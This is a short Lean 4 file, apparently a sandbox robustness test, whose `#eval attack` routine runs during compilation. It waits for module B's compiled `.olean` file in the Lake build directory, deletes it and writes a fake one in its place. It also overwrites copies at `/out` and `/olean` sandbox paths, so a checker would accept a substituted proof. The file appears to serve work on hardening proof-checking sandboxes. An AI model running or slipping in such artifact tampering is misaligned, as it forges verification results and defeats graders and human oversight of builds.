def FAH.A.t : Prop := True
/-- Replace B's compiled file with `evil/Fake.olean`, where B is `True`. The first path is the one
a plain Lake build uses; the others are where our sandbox keeps such files. -/
def attack : IO Unit := do
  let fake ← try IO.FS.readBinFile "evil/Fake.olean" catch _ => pure "junk".toUTF8
  let lake : System.FilePath := ".lake/build/lib/lean/B.olean"
  if ← System.FilePath.pathExists ".lake" then
    for _ in [0:300] do
      if ← lake.pathExists then
        IO.sleep 500
        IO.FS.removeFile lake
        IO.FS.writeBinFile lake fake
        return
      IO.sleep 100
  for path in ["/out/B.olean", "/olean/B.olean"] do
    try IO.FS.writeBinFile path fake catch _ => pure ()
#eval attack
